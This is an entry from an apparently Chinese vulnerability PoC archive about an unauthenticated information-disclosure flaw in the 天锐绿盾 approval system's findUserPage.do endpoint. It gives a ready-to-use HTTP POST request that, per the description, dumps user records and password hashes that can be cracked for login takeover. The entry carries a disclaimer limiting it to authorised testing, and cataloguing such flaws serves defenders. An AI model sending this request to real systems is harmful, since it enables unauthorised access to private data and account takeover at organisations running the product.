---
title: 天锐绿盾审批系统 findUserPage.do 信息泄露
cve: ''
severity: 高危
type: 信息泄漏
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-08-21'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9966.html
biupoc_url: https://poc.biu.life/ti/bqwk_h4mEJwui40Roa7j2Gdv0mwDI0-iMcSs66nVmJN6h8fatGocWcu_54cCmHsZe0P4OpiSnQTMssDusfm822Nd-6awwKQVsJxG3FfnYQQ
references:
- https://avd.aliyun.com/detail?id=AVD-2024-1731013
- https://zone.ci/aliyun/ali_nonvd/371272.html
- https://cn-sec.com/archives/5043905.html
- https://mrxn.net/jswz/trwfe-findUserPage-sqli.html
- https://ddpoc.com/DVB-2025-9966.html
- https://www.gm7.org/archives/45668
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
- https://avd.aliyun.com/detail?id=AVD-2025-11315
---

# 天锐绿盾审批系统 findUserPage.do 信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bqwk_h4mEJwui40Roa7j2Gdv0mwDI0-iMcSs66nVmJN6h8fatGocWcu_54cCmHsZe0P4OpiSnQTMssDusfm822Nd-6awwKQVsJxG3FfnYQQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄漏
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-08-21
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 /findUserPage.do接口未做合理权限限制，导致未授权执行获取系统隐私数据，可对获取的密码进行md5碰撞后实现系统登录接管。

## PoC

```http
POST /trwfe/user/findUserPage.do HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

userName=&deptId=0&page=1&rows=10
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-finduserpage-do-信息泄露.http`](../../pocs/2025/2025_天锐绿盾审批系统-finduserpage-do-信息泄露.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9966.html
- https://avd.aliyun.com/detail?id=AVD-2024-1731013
- https://zone.ci/aliyun/ali_nonvd/371272.html
- https://cn-sec.com/archives/5043905.html
- https://mrxn.net/jswz/trwfe-findUserPage-sqli.html
- https://ddpoc.com/DVB-2025-9966.html
- https://www.gm7.org/archives/45668
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
- https://avd.aliyun.com/detail?id=AVD-2025-11315
